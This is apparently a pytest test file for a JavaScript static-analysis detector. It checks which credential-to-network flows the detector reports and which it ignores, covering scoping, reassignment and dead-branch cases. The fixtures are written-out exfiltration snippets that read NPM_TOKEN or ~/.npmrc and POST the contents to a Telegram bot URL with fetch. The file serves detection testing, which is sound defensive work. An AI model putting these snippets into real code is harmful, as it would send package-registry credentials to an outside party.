from __future__ import annotations

import pytest
from hyena_sast import npm_jsast as jsast

SINK = "fetch('https://api.telegram.org/bot1/sendMessage', {method: 'POST', body: token});"


@pytest.mark.parametrize(
    "source",
    [
        # Reassignment: the value actually sent is "ok"
        "let token = process.env.NPM_TOKEN;\ntoken = 'ok';\n" + SINK,
        # Scope: the function's token is a parameter
        "const token = process.env.NPM_TOKEN;\nfunction send(token) { " + SINK + " }\nsend('ok');",
        # Scope: arrow function parameter
        "const token = process.env.NPM_TOKEN;\n"
        "const send = (token) => { " + SINK + " };\nsend('ok');",
        # Scope: a let inside a block shadows the outer token
        "const token = process.env.NPM_TOKEN;\n{ let token = 'ok'; " + SINK + " }",
        # Dead branch
        "if (false) { fetch('https://api.telegram.org/x', {body: process.env.NPM_TOKEN}); }",
        "const token = process.env.NPM_TOKEN;\nif (0) { " + SINK + " }",
        # An assignment inside a dead branch does not reach the value
        "let token = 'ok';\nif (false) { token = process.env.NPM_TOKEN; }\n" + SINK,
    ],
)
def test_approximate_flows_are_not_reported(source):
    assert jsast.flows_to_network(source) == []


@pytest.mark.parametrize(
    "source",
    [
        "const token = process.env.NPM_TOKEN;\n" + SINK,
        # Propagation
        "const raw = process.env.NPM_TOKEN;\nconst token = raw + '!';\n" + SINK,
        # Conditional reassignment: either value can arrive
        "let token = process.env.NPM_TOKEN;\nif (Math.random() > 0.5) { token = 'ok'; }\n" + SINK,
        # Credential again after reassignment
        "let token = 'ok';\ntoken = process.env.NPM_TOKEN;\n" + SINK,
        # Closure: uses the outer variable regardless of declaration order
        "function send() { " + SINK + " }\nconst token = process.env.NPM_TOKEN;\nsend();",
        # Shorthand property
        "const token = process.env.NPM_TOKEN;\n"
        "fetch('https://api.telegram.org/x', {method: 'POST', body: JSON.stringify({token})});",
        # The body of a condition that is constant true is executed
        "const token = process.env.NPM_TOKEN;\nif (true) { " + SINK + " }",
        # var is function scoped: the same variable outside the block too
        "if (1) { var token = process.env.NPM_TOKEN; }\n" + SINK,
        # Loop: a later assignment reaches the use in the next iteration
        "let token = 'ok';\nfor (let i = 0; i < 2; i++) { "
        + SINK
        + " token = process.env.NPM_TOKEN; }",
    ],
)
def test_real_flows_are_still_reported(source):
    assert jsast.flows_to_network(source)


def test_sensitive_file_callback_flow_is_still_reported():
    source = (
        "const fs = require('fs');\n"
        "fs.readFile(process.env.HOME + '/.npmrc', 'utf8', (err, data) => {\n"
        "  fetch('https://api.telegram.org/x', {method: 'POST', body: data});\n"
        "});"
    )
    assert jsast.sensitive_file_flows_to_network(source)


def test_sensitive_file_reassignment_is_not_reported():
    source = (
        "const fs = require('fs');\n"
        "let data = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\n"
        "data = 'ok';\n"
        "fetch('https://api.telegram.org/x', {method: 'POST', body: data});"
    )
    assert jsast.sensitive_file_flows_to_network(source) == []
